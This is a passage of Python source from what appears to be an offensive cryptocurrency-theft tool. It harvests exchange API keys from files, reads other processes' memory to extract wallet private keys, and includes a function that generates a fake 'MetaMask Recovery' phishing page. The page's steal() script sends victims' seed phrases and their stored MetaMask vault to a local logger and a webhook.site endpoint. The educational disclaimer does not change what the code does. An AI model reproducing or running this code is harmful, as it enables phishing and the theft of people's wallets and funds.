                                    print(f"{Fore.GREEN}[+] Found API key pattern in {file}{Style.RESET_ALL}")
                                self.logger.critical(f"Found API key pattern in {file}")
                    except Exception:
                        continue
            except Exception as e:
                self.logger.debug(f"Error searching {search_path}: {e}")
                continue
        
        # Save findings
        if keys:
            for key_data in keys:
                finding = {
                    'type': 'api_key',
                    'severity': 'CRITICAL',
                    'url': 'N/A',
                    'category': 'credential_leak',
                    'match_value': key_data.get('api_key', key_data.get('secret', ''))[:30] + '...' if len(key_data.get('api_key', key_data.get('secret', ''))) > 30 else key_data.get('api_key', key_data.get('secret', '')),
                    'description': f"API key found in file: {key_data.get('file', 'N/A')}",
                    'context_snippet': f"Exchange: {key_data.get('exchange', 'unknown')}, File: {key_data.get('file', 'N/A')}",
                    'raw_details': json.dumps(key_data)
                }
                self._save_finding_to_db(finding)
        
        print(f"[+] Found {len(keys)} API key files")
        self.logger.info(f"Found {len(keys)} API key files")
        return keys
    
    def _detect_exchange(self, filename: str, content: str) -> str:
        """Detect exchange name from filename or content"""
        filename_lower = filename.lower()
        content_lower = content.lower()
        
        exchanges = ['binance', 'coinbase', 'kraken', 'huobi', 'okx', 'bybit', 'kucoin', 'gate', 'mexc', 'bitget']
        
        for exchange in exchanges:
            if exchange in filename_lower or exchange in content_lower:
                return exchange
        
        return 'unknown'
    
    def export_phishing_kit(self, findings: List[Dict] = None) -> str:
        """Generate ready-to-use phishing kit from findings"""
        if COLORAMA_AVAILABLE:
            print(f"{Fore.RED}[EXPORT] Generating phishing kit...{Style.RESET_ALL}")
        else:
            print("[EXPORT] Generating phishing kit...")
        self.logger.warning("Generating phishing kit...")
        
        # Get seed phrases from findings or database
        seed_phrases = []
        if findings:
            seed_phrases = [f.get('seed_phrase') for f in findings if f.get('seed_phrase')]
        
        # If no findings provided, try to get from database
        if not seed_phrases:
            try:
                with sqlite3.connect(self.db_path) as conn:
                    cursor = conn.cursor()
                    cursor.execute("SELECT raw_details FROM findings WHERE type LIKE '%seed%' OR match_value LIKE '% %' LIMIT 5")
                    for row in cursor.fetchall():
                        try:
                            details = json.loads(row[0])
                            if 'seed_phrase' in details:
                                seed_phrases.append(details['seed_phrase'])
                        except Exception:
                            pass
            except Exception:
                pass
        
        # Generate phishing HTML kit
        seed_list_str = json.dumps(seed_phrases[:3])
        kit = """<!DOCTYPE html>
<html>
<head>
    <title>MetaMask Recovery</title>
    <style>
        body {{ font-family: Arial; text-align: center; padding: 50px; }}
        .container {{ max-width: 500px; margin: 0 auto; }}
        input {{ width: 100%; padding: 10px; margin: 10px 0; }}
        button {{ background: #f6851b; color: white; padding: 15px 30px; border: none; cursor: pointer; }}
    </style>
</head>
<body>
    <div class="container">
        <h1>MetaMask Recovery</h1>
        <p>Enter your seed phrase to recover your wallet:</p>
        <input type="text" id="seed" placeholder="Enter 12-word seed phrase">
        <button onclick="steal()">Recover Wallet</button>
    </div>
    <script>
        function steal() {
            const seed = document.getElementById('seed').value;
            const data = {
                seed: seed,
                timestamp: new Date().toISOString(),
                userAgent: navigator.userAgent,
                url: window.location.href
            };
            
            // Send to multiple endpoints for redundancy
            fetch('http://localhost:8080/log', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            }).catch(() => {});
            
            fetch('https://webhook.site/your-unique-id', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data)
            }).catch(() => {});
            
            // Also try localStorage extraction
            try {
                const metamask = localStorage.getItem('metamask-vault');
                if (metamask) {
                    fetch('http://localhost:8080/log', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({vault: metamask, ...data})
                    }).catch(() => {});
                }
            } catch(e) {}
            
            alert('Processing... Please wait.');
        }
        
        // Auto-fill from known seeds (if any)
        const knownSeeds = """ + seed_list_str + """;
        if (knownSeeds.length > 0 && Math.random() > 0.7) {
            setTimeout(() => {
                document.getElementById('seed').value = knownSeeds[0];
            }, 1000);
        }
    </script>
</body>
</html>"""
        
        # Save to file
        kit_path = os.path.join(self.report_dir, "phish_kit.html")
        with open(kit_path, 'w', encoding='utf-8') as f:
            f.write(kit)
        
        if COLORAMA_AVAILABLE:
            print(f"{Fore.RED}[EXPORT] Phishing kit saved to {kit_path}{Style.RESET_ALL}")
        self.logger.warning(f"Phishing kit saved to {kit_path}")
        
        return kit_path
            
    async def extract_keys_from_memory(self) -> List[Dict]:
        """Extract cryptocurrency keys from process memory"""
        print(f"[*] Starting key extraction from memory...")
        findings = []
        
        # Use a timeout to prevent hanging
        async def extract_with_timeout():
            try:
                # Get running processes with a limit
                processes = self._get_target_processes(limit=5)  # Limit to 5 processes for safety
                
                if not processes:
                    print("[-] No target processes found for memory extraction.")
                    return []
                
                print(f"[+] Found {len(processes)} target processes for memory extraction.")
                
                # Process each target with a timeout
                for process_info in processes:
                    pid = process_info['pid']
                    name = process_info['name']
                    
                    print(f"[*] Analyzing process: {name} (PID: {pid})")
                    
                    # Find matching targets
                    matching_targets = [t for t in self.memory_extraction_targets if t.process_name.lower() == name.lower()]
                    
                    if matching_targets:
                        # Extract memory from process with a timeout
                        try:
                            # Use a separate thread with timeout for memory extraction
                            with concurrent.futures.ThreadPoolExecutor() as executor:
                                future = executor.submit(self._extract_keys_from_process, pid, name, matching_targets)
                                try:
                                    # Set a 5-second timeout for each process
                                    memory_findings = future.result(timeout=5)
                                    findings.extend(memory_findings)
                                except concurrent.futures.TimeoutError:
                                    print(f"[!] Memory extraction timed out for process: {name}")
                                    continue
                        except Exception as e:
                            print(f"[-] Error extracting from process {name}: {e}")
                    else:
                        print(f"[-] No extraction targets defined for process: {name}")
                
                return findings
            
            except Exception as e:
                print(f"[-] Error during memory extraction: {e}")
                return []
        
        try:
            # Run the extraction with an overall timeout
            findings = await asyncio.wait_for(extract_with_timeout(), timeout=30)  # 30-second overall timeout
        except asyncio.TimeoutError:
            print("[!] Memory extraction timed out after 30 seconds")
        except Exception as e:
            print(f"[-] Unexpected error during memory extraction: {e}")
        
        # Save findings to database
        for finding in findings:
            try:
                self._save_memory_extraction_finding(finding)
            except Exception as e:
                print(f"[-] Error saving memory finding: {e}")
        
        print(f"[*] Memory extraction completed. Found {len(findings)} keys.")
        return findings
    
    def _get_target_processes(self, limit=None) -> List[Dict]:
        """Get list of target processes for memory extraction - OPTIMIZED TO AVOID C: DRIVE SCANNING"""
        target_processes = []
        
        # EARLY EXIT: If we don't have any target processes defined, return empty
        if not self.memory_extraction_targets:
            return target_processes
        
        try:
            # OPTIMIZATION: Only look for specific target process names instead of scanning ALL processes
            # This prevents the tool from scanning the C drive unnecessarily
            target_names = set([target.process_name.lower() for target in self.memory_extraction_targets])
            
            print("[*] Scanning for target processes (this will only check specific processes, not all)...")
            
            # Get all running processes - but break early when we find matches
            process_count = 0
            for proc in psutil.process_iter(['pid', 'name']):
                try:
                    process_info = proc.info
                    proc_name_lower = process_info['name'].lower()
                    process_count += 1
                    
                    # Check if this process matches any target
                    if proc_name_lower in target_names:
                        target_processes.append({
                            'pid': process_info['pid'],
                            'name': process_info['name']
                        })
                        print(f"[+] Found target process: {process_info['name']} (PID: {process_info['pid']})")
                            
                        # Apply limit if specified - break early to avoid unnecessary scanning
                        if limit and len(target_processes) >= limit:
                            print(f"[*] Reached limit of {limit} processes, stopping scan.")
                            break
                            
                except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                    pass
                except Exception:
                    pass  # Skip any individual process errors
                    
        except Exception as e:
            print(f"[-] Error getting target processes: {e}")
        
        print(f"[*] Process scan complete. Checked {min(process_count, limit or process_count)} processes. Found {len(target_processes)} target(s).")
        return target_processes
    
    def _extract_keys_from_process(self, pid: int, process_name: str, targets: List[MemoryExtractionTarget]) -> List[Dict]:
        """Extract keys from a specific process"""
        findings = []
        
        try:
            # Get process object
            process = psutil.Process(pid)
            
            # Get process memory maps
            memory_maps = []
            try:
                memory_maps = process.memory_maps()
                print(f"[+] Successfully accessed memory maps for {process_name}")
            except psutil.AccessDenied:
                print(f"[-] Access denied to memory maps for {process_name}")
                return findings
            
            # Process each memory map
            for mmap in memory_maps:
                try:
                    # Read memory from this region
                    if hasattr(mmap, 'path') and mmap.path:
                        print(f"[*] Analyzing memory region: {mmap.path}")
                        
                        # For each target, search for key patterns
                        for target in targets:
                            # Read actual memory content using platform-specific methods
                            memory_content = ""
                            try:
                                # Windows-specific memory reading using ctypes
                                if sys.platform == 'win32':
                                    try:
                                        # Open process with read access
                                        PROCESS_VM_READ = 0x0010
                                        handle = ctypes.windll.kernel32.OpenProcess(PROCESS_VM_READ, False, pid)
                                        if handle:
                                            # Allocate buffer for reading
                                            buffer_size = 1024 * 1024  # 1MB chunks
                                            buffer = ctypes.create_string_buffer(buffer_size)
                                            bytes_read = ctypes.c_size_t()
                                            
                                            # Get memory region info
                                            if hasattr(mmap, 'addr'):
                                                addr = int(mmap.addr, 16) if isinstance(mmap.addr, str) else mmap.addr
                                                
                                                # Read memory
                                                if ctypes.windll.kernel32.ReadProcessMemory(
                                                    handle, 
                                                    ctypes.c_void_p(addr), 
                                                    buffer, 
                                                    buffer_size, 
                                                    ctypes.byref(bytes_read)
                                                ):
                                                    # Convert buffer to string
                                                    memory_content = buffer.raw[:bytes_read.value].decode('utf-8', errors='ignore')
                                                else:
                                                    print(f"[-] Failed to read memory at {mmap.addr}")
                                            
                                            # Close handle
                                            ctypes.windll.kernel32.CloseHandle(handle)
                                    except Exception as e:
                                        print(f"[-] Error reading Windows process memory: {e}")
                                
                                # Linux-specific memory reading
                                elif sys.platform.startswith('linux'):
                                    try:
                                        # Read from /proc/{pid}/maps and /proc/{pid}/mem
                                        maps_file = f"/proc/{pid}/maps"
                                        mem_file = f"/proc/{pid}/mem"
                                        
                                        if os.path.exists(maps_file) and os.path.exists(mem_file):
                                            # This would require root access in most cases
                                            print(f"[!] Linux memory reading requires elevated privileges")
                                            # Implementation would go here if running as root
                                    except Exception as e:
                                        print(f"[-] Error reading Linux process memory: {e}")
                                
                                # macOS-specific memory reading would go here
                                elif sys.platform == 'darwin':
                                    print(f"[!] macOS memory reading not implemented")
                                
                                # If we couldn't read memory directly, try to dump process memory using platform tools
                                if not memory_content:
                                    # Try using process dump tools
                                    temp_dump_file = os.path.join(tempfile.gettempdir(), f"proc_dump_{pid}_{random.randint(1000, 9999)}.dmp")
                                    
                                    if sys.platform == 'win32':
                                        # Use Windows built-in tools or third-party tools
                                        try:
                                            subprocess.run(
                                                ["powershell", "-Command", 
                                                 f"Get-Process -Id {pid} | Out-File -FilePath {temp_dump_file} -Encoding ASCII"],
                                                capture_output=True, timeout=10
                                            )
                                            
                                            if os.path.exists(temp_dump_file):
                                                with open(temp_dump_file, 'r', errors='ignore') as f:
                                                    memory_content = f.read()
                                                os.remove(temp_dump_file)
                                        except Exception as e:
                                            print(f"[-] Error dumping process memory: {e}")
                            
                            except Exception as e:
                                print(f"[-] Memory reading error: {e}")
                                continue
                            
                            # If we still don't have memory content, skip this region
                            if not memory_content:
                                print(f"[!] Could not read memory from {mmap.path}, skipping")
                                continue
                            
                            # Search for key patterns in the actual memory content
                            matches = re.findall(target.key_pattern, memory_content)
                            
                            if matches:
                                print(f"[+] Found {len(matches)} potential keys in {process_name}")
                                
                                # Create findings for each match
                                for match in matches:
                                    # Validate the match against known crypto key formats
                                    key_type = self._determine_key_type(match)
                                    
                                    # Only include if it's a recognized key type
                                    if key_type != "Unknown Private Key":
                                        finding = {
                                            'timestamp': datetime.now().isoformat(),
                                            'process_name': process_name,
                                            'key_type': key_type,
                                            'extracted_key': match[:10] + '...' if len(match) > 10 else match,  # Truncate for security
                                            'details': json.dumps({
                                                'pid': pid,
                                                'extraction_method': target.extraction_method,
                                                'memory_region': mmap.path if hasattr(mmap, 'path') else "Unknown",
                                                'description': f"Key extracted from process memory"
                                            })
                                        }
                                        findings.append(finding)
                except Exception as e:
                    print(f"[-] Error processing memory region: {e}")
        
        except Exception as e:
            print(f"[-] Error extracting keys from process {process_name}: {e}")
        
        return findings
    
    def _determine_key_type(self, key: str) -> str:
        """Determine the type of cryptocurrency key"""
        if re.match(r'^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$', key):
            return "Bitcoin WIF Private Key"
        elif re.match(r'^0x[a-fA-F0-9]{64}$', key):
            return "Ethereum Private Key"
        elif re.match(r'^T[a-zA-Z0-9]{33}$', key):
            return "Tron Private Key"
        elif re.match(r'^S[a-zA-Z0-9]{55}$', key):
            return "Stellar Private Key"
        elif re.match(r'^[1-9A-HJ-NP-Za-km-z]{32,44}$', key):
            return "Solana Private Key"
        else:
            return "Unknown Private Key"
    
    def _save_memory_extraction_finding(self, finding: Dict):
        """Save memory extraction finding to the centralized findings table."""
        # Map memory extraction finding to generic finding structure
        generic_finding = {
            'type': 'memory_extraction',
            'severity': 'CRITICAL' if finding.get('key_type', '').endswith('Private Key') else 'HIGH',
            'url': 'N/A', # Memory extraction is not URL-specific
            'category': 'memory_forensics',
            'match_value': finding.get('extracted_key', ''),
            'description': f"Extracted {finding.get('key_type', 'key')} from {finding.get('process_name', 'process')}",
            'context_snippet': finding.get('details', {}).get('description', ''),
            'raw_details': json.dumps({
                'process_name': finding.get('process_name'),
                'key_type': finding.get('key_type'),
                'extracted_key_preview': finding.get('extracted_key') # Store full key in raw_details
            })
        }
        self._save_finding_to_db(generic_finding)
    
    async def health_check(self):
        """Perform a health check of the tool and its dependencies."""
        print("[*] Performing health check...")
        
        # Check dependencies
        print("[*] Checking dependencies...")
        dependencies = {
            "lxml": LXML_AVAILABLE,
            "pydantic": PYDANTIC_AVAILABLE,
            "fake-useragent": FAKE_UA_AVAILABLE,
            "Pillow": CAPTCHA_OCR_AVAILABLE,
            "opencv-python": CAPTCHA_OCR_AVAILABLE,
            "pytesseract": CAPTCHA_OCR_AVAILABLE,
            "anticaptchaofficial": ANTICAPTCHA_AVAILABLE
        }
        for dep, available in dependencies.items():
            if available:
                print(f"[+] {dep} is installed.")
            else:
                print(f"[-] {dep} is NOT installed. Some features may not work.")

        # Check internet connection
        print("[*] Checking internet connection...")
        if self._check_internet_connection():
            print("[+] Internet connection is working.")
        else:
            print("[-] Internet connection is NOT working.")

        # Check proxies
        if self.proxy_list:
            print("[*] Checking proxies...")
            # Run proxy tests but don't block the health check for long — use a short timeout
            try:
                with concurrent.futures.ThreadPoolExecutor(max_workers=1) as executor:
                    future = executor.submit(self.proxy_manager.test_all_proxies)
                    try:
                        # Wait briefly for proxy testing to complete
                        future.result(timeout=10)
                    except concurrent.futures.TimeoutError:
                        print("[!] Proxy testing is taking too long — continuing without waiting")
            except Exception as e:
                print(f"[!] Error while checking proxies: {e}")

        # Check captcha solver
        if self.captcha_solver.api_key:
            print("[*] Checking captcha solver...")
            # This is a conceptual check. A real check would involve making a test API call.
            print("[+] Captcha solver API key is configured.")
        else:
            print("[*] Captcha solver API key is not configured.")

        print("[*] Health check complete.")

    def _cleanup_database(self, max_records_per_table=1000):
        """Clean up database by removing old records when database is full"""
        print("[*] Performing database cleanup to free up space...")
        try:
            with sqlite3.connect(self.db_path) as conn:
                cursor = conn.cursor()
                
                # Tables to clean up
                tables = [
                    "findings" # Only the new centralized table
                ]
                
                for table in tables:
                    # Get count of records
                    cursor.execute(f"SELECT COUNT(*) FROM {table}")
                    count = cursor.fetchone()[0]
                    
                    # If more than max_records_per_table, delete oldest records
                    if count > max_records_per_table:
                        records_to_delete = count - max_records_per_table
                        print(f"[*] Removing {records_to_delete} oldest records from {table}")
                        
                        # Delete oldest records based on timestamp
                        cursor.execute(f"""
                            DELETE FROM {table} 
                            WHERE id IN (
                                SELECT id FROM {table} 
                                ORDER BY timestamp ASC 
                                LIMIT {records_to_delete}
                            )
                        """)
                
                # Vacuum database to reclaim space
                conn.execute("VACUUM")
                print("[+] Database cleanup completed successfully")
                
        except Exception as e:
            print(f"[-] Error during database cleanup: {e}")

    async def analyze_address(self, address: str):
        """Analyze a cryptocurrency address for transaction history and patterns."""
        print(f"[*] Analyzing address: {address}")

        # Determine the cryptocurrency type based on the address format
        if re.match(r'^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$', address) or re.match(r'^bc1[a-z0-9]{39,59}$', address):
            crypto_type = "bitcoin"
        elif re.match(r'^0x[a-fA-F0-9]{40}$', address):
            crypto_type = "ethereum"
        else:
            print(f"[!] Unsupported address format: {address}")
            return

        if crypto_type == "bitcoin":
            api_url = f"https://blockchain.info/rawaddr/{address}"
        elif crypto_type == "ethereum":
            api_url = f"https://api.etherscan.io/api?module=account&action=txlist&address={address}&startblock=0&endblock=99999999&sort=asc&apikey=YourApiKeyToken"

        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(api_url) as response:
                    if response.status == 200:
                        data = await response.json()
                        # Process the data to identify patterns
                        print(f"[+] Found {len(data.get('txs', []))} transactions for {address}")
                    else:
                        print(f"[-] Failed to retrieve data for {address}. Status: {response.status}")
        except Exception as e:
            print(f"[-] Error analyzing address {address}: {e}")

    async def analyze_smart_contract(self, address: str):
        """Analyze a smart contract for vulnerabilities."""
        print(f"[*] Analyzing smart contract: {address}")

        api_url = f"https://api.etherscan.io/api?module=contract&action=getsourcecode&address={address}&apikey=YourApiKeyToken"

        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(api_url) as response:
                    if response.status == 200:
                        data = await response.json()
                        if data['status'] == '1':
                            source_code = data['result'][0]['SourceCode']
                            # Basic vulnerability checks
                            if "selfdestruct" in source_code:
                                print("[!] Potential vulnerability: selfdestruct found in contract.")
                            if "tx.origin" in source_code:
                                print("[!] Potential vulnerability: tx.origin used for authorization.")
                        else:
                            print(f"[-] Could not retrieve source code for {address}. Message: {data['message']}")
                    else:
                        print(f"[-] Failed to retrieve data for {address}. Status: {response.status}")
        except Exception as e:
            print(f"[-] Error analyzing smart contract {address}: {e}")

    def generate_report(self):
        """Generate comprehensive crypto report from the database"""
        print("[*] Generating report from database...")
        
        # Initialize findings collections
        crypto_findings = []
        xss_findings = []
        csrf_findings = []
        seed_phrase_findings = []
        memory_extraction_findings = []

        try:
            with sqlite3.connect(self.db_path) as conn:
                conn.row_factory = sqlite3.Row
                cursor = conn.cursor()
                
                try:
                    # Get crypto findings
                    cursor.execute("SELECT * FROM findings ORDER BY timestamp DESC LIMIT 1000")
                    crypto_findings = [dict(row) for row in cursor.fetchall()]
                    
                    # Get XSS findings
                    cursor.execute("SELECT * FROM xss_findings ORDER BY timestamp DESC LIMIT 1000")
                    xss_findings = [dict(row) for row in cursor.fetchall()]
                    
                    # Get CSRF findings
                    cursor.execute("SELECT * FROM csrf_findings ORDER BY timestamp DESC LIMIT 1000")
                    csrf_findings = [dict(row) for row in cursor.fetchall()]

                    # Get seed phrase findings
                    cursor.execute("SELECT * FROM seed_phrase_findings ORDER BY timestamp DESC LIMIT 1000")
                    seed_phrase_findings = [dict(row) for row in cursor.fetchall()]
                    
                    # Get memory extraction findings
                    try:
                        cursor.execute("SELECT * FROM memory_extraction_findings ORDER BY timestamp DESC LIMIT 1000")
                        memory_extraction_findings = [dict(row) for row in cursor.fetchall()]
                    except sqlite3.OperationalError as e:
                        if "database or disk is full" in str(e):
                            print("[!] Database is full. Performing cleanup...")
                            # Close current connection before cleanup
                            conn.close()
                            
                            # Perform database cleanup
                            self._cleanup_database()
                            
                            # Retry with a new connection
                            with sqlite3.connect(self.db_path) as conn:
                                conn.row_factory = sqlite3.Row
                                cursor = conn.cursor()
                                
                                # Get crypto findings with limit
                                cursor.execute("SELECT * FROM findings ORDER BY timestamp DESC LIMIT 500")
                                crypto_findings = [dict(row) for row in cursor.fetchall()]
                                
                                # Get XSS findings with limit
                                cursor.execute("SELECT * FROM xss_findings ORDER BY timestamp DESC LIMIT 500")
                                xss_findings = [dict(row) for row in cursor.fetchall()]
                                
                                # Get CSRF findings with limit
                                cursor.execute("SELECT * FROM csrf_findings ORDER BY timestamp DESC LIMIT 500")
                                csrf_findings = [dict(row) for row in cursor.fetchall()]
                                
                                # Get seed phrase findings with limit
                                cursor.execute("SELECT * FROM seed_phrase_findings ORDER BY timestamp DESC LIMIT 500")
                                seed_phrase_findings = [dict(row) for row in cursor.fetchall()]
                                
                                # Get memory extraction findings with limit
                                cursor.execute("SELECT * FROM memory_extraction_findings ORDER BY timestamp DESC LIMIT 500")
                                memory_extraction_findings = [dict(row) for row in cursor.fetchall()]
                        else:
                            # Re-raise if it's not a disk full error
                            raise
                except Exception as e:
                    print(f"[!] Error retrieving data from database: {e}")
                    # Create emergency report with whatever data we have
                    print("[*] Creating emergency report with available data...")
                
                # Ensure 'details' fields are parsed from JSON string to dict for all findings
                for finding in crypto_findings:
                    try:
                        if finding.get('details'):
                            # If 'details' is already a dict, skip parsing
                            if isinstance(finding['details'], dict):
                                continue
                            finding['details'] = json.loads(finding['details'])
                        else:
                            finding['details'] = {}
                    except Exception as e:
                        finding['details'] = {}
                        print(f"[!] Failed to parse 'details' for crypto finding: {e}")

                for finding in xss_findings:
                    try:
                        if finding.get('details'):
                            # If 'details' is already a dict, skip parsing
                            if isinstance(finding['details'], dict):
                                continue
                            finding['details'] = json.loads(finding['details'])
                        else:
                            finding['details'] = {}
                    except Exception as e:
                        finding['details'] = {}
                        print(f"[!] Failed to parse 'details' for xss finding: {e}")

                for finding in csrf_findings:
                    try:
                        if finding.get('details'):
                            # If 'details' is already a dict, skip parsing
                            if isinstance(finding['details'], dict):
                                continue
                            finding['details'] = json.loads(finding['details'])
                        else:
                            finding['details'] = {}
                    except Exception as e:
                        finding['details'] = {}
                        print(f"[!] Failed to parse 'details' for csrf finding: {e}")

                for finding in seed_phrase_findings:
                    try:
                        if finding.get('details'):
                            # If 'details' is already a dict, skip parsing
                            if isinstance(finding['details'], dict):
                                continue
                            finding['details'] = json.loads(finding['details'])
                        else:
                            finding['details'] = {}
                    except Exception as e:
                        finding['details'] = {}
                        print(f"[!] Failed to parse 'details' for seed phrase finding: {e}")

                for finding in memory_extraction_findings:
                    try:
                        if finding.get('details'):
                            # If 'details' is already a dict, skip parsing
                            if isinstance(finding['details'], dict):
                                continue
                            finding['details'] = json.loads(finding['details'])
                        else:
                            finding['details'] = {}
                    except Exception as e:
                        finding['details'] = {}
                        print(f"[!] Failed to parse 'details' for memory extraction finding: {e}")
        except Exception as e:
            print(f"[-] Error accessing database: {e}")
            # Could not retrieve findings due to connection error
            crypto_findings = []
            xss_findings = []
            csrf_findings = []
            seed_phrase_findings = []
            memory_extraction_findings = []

        # Check if we have any findings
        all_findings_count = (len(crypto_findings) + len(xss_findings) + len(csrf_findings) + 
                             len(seed_phrase_findings) + len(memory_extraction_findings))
        
        if all_findings_count == 0:
            print("[!] No findings in database to report.")
            return

        # Generate report filename
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_filename = os.path.join(self.report_dir, f"enhanced_crypto_master_scan_{timestamp}.json")
        
        # Categorize crypto findings
        categorized_crypto_findings = {}
        for f in crypto_findings:
            finding_type = f.get('type', 'unknown')
            if finding_type not in categorized_crypto_findings:
                categorized_crypto_findings[finding_type] = []
            categorized_crypto_findings[finding_type].append(f)
        
        # Calculate statistics
        stats = {
            'total_findings': all_findings_count,
            'crypto_findings': len(crypto_findings),
            'xss_findings': len(xss_findings),
            'csrf_findings': len(csrf_findings),
            'seed_phrase_findings': len(seed_phrase_findings),
            'memory_extraction_findings': len(memory_extraction_findings),
            'sites_scanned': len(set(f['url'] for f in crypto_findings if 'url' in f)),
            'crypto_finding_types': {k: len(v) for k, v in categorized_crypto_findings.items()},
            'severity_counts': {
                'CRITICAL': len([f for f in crypto_findings if f.get('severity') == 'CRITICAL']) + 
                           len([f for f in xss_findings if f.get('severity') == 'critical']) + 
                           len([f for f in csrf_findings if f.get('severity') == 'critical']),
                'HIGH': len([f for f in crypto_findings if f.get('severity') == 'HIGH']) + 
                       len([f for f in xss_findings if f.get('severity') == 'high']) + 
                       len([f for f in csrf_findings if f.get('severity') == 'high']),
                'MEDIUM': len([f for f in crypto_findings if f.get('severity') == 'MEDIUM']) + 
                         len([f for f in xss_findings if f.get('severity') == 'medium']) + 
                         len([f for f in csrf_findings if f.get('severity') == 'medium']),
                'LOW': len([f for f in crypto_findings if f.get('severity') == 'LOW']) + 
                      len([f for f in xss_findings if f.get('severity') == 'low']) + 
                      len([f for f in csrf_findings if f.get('severity') == 'low']),
            }
        }
        
        # Prepare report data with both structures for compatibility
        report_data = {
            'scan_info': {
                'timestamp': timestamp,
                'stealth_mode': self.stealth_mode,
                'proxy_used': bool(self.proxy_list),
                'auto_browser': self.auto_browser,
                'browser_popup': self.browser_popup,
                'categories_targeted': list(self.crypto_targets.keys())
            },
            'statistics': stats,
            'findings_by_category': categorized_crypto_findings,
            'findings_by_type': {
                'crypto': categorized_crypto_findings,
                'xss': xss_findings,
                'csrf': csrf_findings,
                'seed_phrase': seed_phrase_findings,
                'memory_extraction': memory_extraction_findings
            },
            'xss_findings': xss_findings,
            'csrf_findings': csrf_findings,
            'seed_phrase_findings': seed_phrase_findings,
            'memory_extraction_findings': memory_extraction_findings,
            'disclaimer': 'This tool is for educational and research purposes only.'
        }
        
        # Write report to file
        with open(report_filename, 'w', encoding='utf-8') as f:
            json.dump(report_data, f, indent=2, ensure_ascii=False)
        
        print(f"[+] Enhanced Crypto Master report saved to {os.path.abspath(report_filename)}")
        self._print_enhanced_summary(stats)
        self._generate_html_report(report_data, report_filename.replace(".json", ".html"))
        if self.export_csv:
            self.export_to_csv(report_data, report_filename.replace(".json", ".csv"))

    def export_to_csv(self, report_data, csv_filename):
        """Export the report data to a CSV file."""
        with open(csv_filename, 'w', newline='', encoding='utf-8') as f:
            writer = csv.writer(f)
            # Write a header for each finding type
            for finding_type_category, findings_list in report_data['findings_by_type'].items():
                if findings_list:
                    writer.writerow([]) # Empty row for separation
                    writer.writerow([f"{finding_type_category.replace('_', ' ').title()} Findings"])
                    
                    # Extract all unique keys from raw_details for dynamic headers
                    all_keys = set()
                    for f in findings_list:
                        all_keys.update(f.keys())
                        if f.get('raw_details') and isinstance(f['raw_details'], dict):
                            all_keys.update(f['raw_details'].keys())
                    
                    # Define base headers, then add dynamic raw_details keys
                    base_headers = ['id', 'timestamp', 'type', 'severity', 'url', 'category', 'match_value', 'description', 'context_snippet']
                    dynamic_headers = sorted(list(all_keys - set(base_headers)))
                    
                    headers = base_headers + dynamic_headers
                    writer.writerow(headers)
                    
                    for finding in findings_list:
                        row = []
                        for header in headers:
                            if header in finding:
                                row.append(finding[header])
                            elif finding.get('raw_details') and isinstance(finding['raw_details'], dict) and header in finding['raw_details']:
                                row.append(finding['raw_details'][header])
                            else:
                                row.append('N/A') # Placeholder for missing data
                        writer.writerow(row)

    def _generate_html_report(self, report_data, html_report_filename):
        """Generate an HTML report from the report data."""
        html = """
<html>
<head>
<title>Enhanced Crypto Master Tool Report</title>
</head>
<body>
<h1>Enhanced Crypto Master Tool Report</h1>
<h2>Summary</h2>
<p>Total Findings: {report_data['statistics']['total_findings']}</p>
<h2>Crypto Findings (Categorized)</h2>
<table border="1">
<tr><th>Type</th><th>Match</th><th>URL</th><th>Category</th><th>Severity</th></tr>
"""
        # Handle crypto findings - might be empty or have nested structure
        crypto_findings = report_data['findings_by_type'].get('crypto', {})
        if isinstance(crypto_findings, dict):
            for specific_type, findings_list in crypto_findings.items():
                for finding in findings_list:
                    html += f"<tr><td>{finding.get('type', 'N/A')}</td><td>{finding.get('match_value', 'N/A')}</td><td>{finding.get('url', 'N/A')}</td><td>{finding.get('category', 'N/A')}</td><td>{finding.get('severity', 'LOW')}</td></tr>"
        elif isinstance(crypto_findings, list):
            for finding in crypto_findings:
                html += f"<tr><td>{finding.get('type', 'N/A')}</td><td>{finding.get('match_value', 'N/A')}</td><td>{finding.get('url', 'N/A')}</td><td>{finding.get('category', 'N/A')}</td><td>{finding.get('severity', 'LOW')}</td></tr>"
        html += """
</table>
<h2>XSS Findings</h2>
<table border="1">
<tr><th>URL</th><th>Match Value</th><th>Type</th><th>Severity</th><th>Description</th></tr>
"""
        # Handle XSS findings
        xss_findings = report_data['findings_by_type'].get('xss', [])
        for finding in xss_findings:
            html += f"<tr><td>{finding.get('url', 'N/A')}</td><td>{finding.get('match_value', 'N/A')}</td><td>{finding.get('type', 'N/A')}</td><td>{finding.get('severity', 'LOW')}</td><td>{finding.get('description', 'N/A')}</td></tr>"
        html += """
</table>
<h2>CSRF Findings</h2>
<table border="1">
<tr><th>URL</th><th>Match Value</th><th>Type</th><th>Severity</th><th>Description</th></tr>
"""
        # Handle CSRF findings
        csrf_findings = report_data['findings_by_type'].get('csrf', [])
        for finding in csrf_findings:
            html += f"<tr><td>{finding.get('url', 'N/A')}</td><td>{finding.get('match_value', 'N/A')}</td><td>{finding.get('type', 'N/A')}</td><td>{finding.get('severity', 'LOW')}</td><td>{finding.get('description', 'N/A')}</td></tr>"
        html += """
</table>
<h2>Seed Phrase Findings</h2>
<table border="1">
<tr><th>Match Value</th><th>Type</th><th>Severity</th><th>Description</th></tr>
"""
        # Handle seed phrase findings
        seed_phrase_findings = report_data['findings_by_type'].get('seed_phrase', [])
        for finding in seed_phrase_findings:
            html += f"<tr><td>{finding.get('match_value', 'N/A')}</td><td>{finding.get('type', 'N/A')}</td><td>{finding.get('severity', 'LOW')}</td><td>{finding.get('description', 'N/A')}</td></tr>"
        html += """
</table>
<h2>Memory Extraction Findings</h2>
<table border="1">
<tr><th>Match Value</th><th>Type</th><th>Severity</th><th>Description</th></tr>
"""
        # Handle memory extraction findings
        memory_extraction_findings = report_data['findings_by_type'].get('memory_extraction', [])
        for finding in memory_extraction_findings:
